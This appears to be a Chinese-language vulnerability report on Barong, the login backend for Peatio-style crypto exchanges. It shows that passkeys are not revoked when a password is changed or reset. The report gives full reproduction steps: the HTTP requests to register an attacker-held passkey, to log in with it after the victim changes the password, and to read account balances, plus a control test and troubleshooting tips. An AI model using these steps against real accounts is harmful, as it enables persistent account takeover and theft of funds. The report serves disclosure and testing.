# Barong（Peatio 系交易所）WebAuthn passkey 不随口令变更吊销

## 结论

口令变更流程只撤销会话，不注销 WebAuthn 凭据。改密后同一 passkey 私钥仍可断言登录并签发新会话；
显式 DELETE 凭据后同私钥立即 401 —— 吊销机制本身有效，问题是改密/重置流程不触发。

## 前置条件

1. 目标为 Barong 后端（Rails）：`/api/v2/auth/resource/...`（用户资源）、`/api/v2/auth/identity/...`（登录/匿名断言）、
   `/api/v2/peatio/...`（交易账户）。
2. 受害账号已启用 2FA（`otp:true`）。
3. 攻击者曾持有该账号一个有效会话 + 当窗 TOTP，并成功注册了一条自建 passkey（保留私钥/软件认证器状态）。
4. 匿名断言端点可用、不经口令。

## 复现步骤

### 0) 基线

    GET /api/v2/auth/resource/users/me
    Cookie: <品牌>_id=<会话>
    → 200，含 "otp":true

### 1) 注册攻击者自建 passkey（需会话 + CSRF + TOTP）

    POST /api/v2/auth/resource/users/passkeys/begin
    Cookie: <品牌>_id=<会话>
    X-CSRF-Token: <csrf>
    {"otp_code":"<当窗TOTP>"}
    → 200 {rpId:"<域>", ...}

    POST /api/v2/auth/resource/users/passkeys/finish
    <WebAuthn attestation>
    → 200 {"id":930,"credential_id":"<cred>"}

保存认证器私钥与 signCount。

### 2) 受害者改密（已认证路径）

    POST /api/v2/auth/resource/users/password/generate_code/
    {"type":"email"}
    → 200（邮箱收码）

    PUT /api/v2/auth/resource/users/password
    {"old_password":"...","new_password":"...","confirm_password":"...",
     "otp_code":"<TOTP>","email_code":"<6位>"}
    → 201 {"status":201}

    旧会话 GET /api/v2/auth/resource/users/me
    → 401 {"errors":["authz.invalid_session"]}

这一步是关键前置证明：改密真实生效，旧会话已被撤销。

### 3) 缺口判定：改密后用同一私钥断言登录

    POST /api/v2/auth/identity/users/passkeys/begin      （匿名，body {}）
    → 200 challenge

    POST /api/v2/auth/identity/users/passkeys/finish
    {"id":"...","rawId":"...","type":"public-key",
     "response":{"clientDataJSON":"...","authenticatorData":"...",
                 "signature":"...","userHandle":"..."}}
    → HTTP 200
      Set-Cookie: <品牌>_id=<新会话>
      body {"id":<uid>,"otp":true,...}

    GET /api/v2/auth/resource/users/me            → 200
    GET /api/v2/auth/resource/users/passkeys      → 200（列表仍含 id=930）
    GET /api/v2/peatio/account/balances/spot      → 200

### 4) 未认证「忘记密码」重置链同样不吊销

`generate_code` → `confirm_code` 200 之后，用同一私钥断言，仍 200 + 新会话。

### 5) 对照实验（必做）

    DELETE /api/v2/auth/resource/users/passkeys
    Cookie: <品牌>_id=<会话>; X-CSRF-Token: <csrf>
    {"id":930,"otp_code":"<当窗TOTP>"}
    → 200 {"status":200}；列表 []
    → 同私钥再断言：401 identity.session.invalid_params

## 判据

- 成立：改密 201 + 旧会话 401（改密生效） ∧ 旧私钥断言 200 + Set-Cookie（凭据未吊销） ∧ 新会话可读 me/passkeys/balances。
- 仅 200 不算完：必须回读凭据列表（id 仍在）与私有数据，排除"登录成功但绑定到别的身份"。
- 对照不成立（DELETE 后仍 200）时，问题在断言端点校验弱，不要归因为吊销缺口。

## 失败常见原因

- 断言 401 `identity.session.invalid_params`：signCount 未递增、challenge 过期、rpId/origin 不匹配。
- begin 401/403：断言端点被开关关闭，或该部署要求 CSRF/设备指纹。
- 改密 400/403：TOTP 或邮箱码过期（一次性，取一次用一个）；或新口令不满足策略。
- 改密后断言即 401：该版本已在改密时清理凭据（逐版本确认，不要默认通用）。
- 旧会话未 401：改密未真正生效，此时"passkey 仍可用"不能作为缺口证据。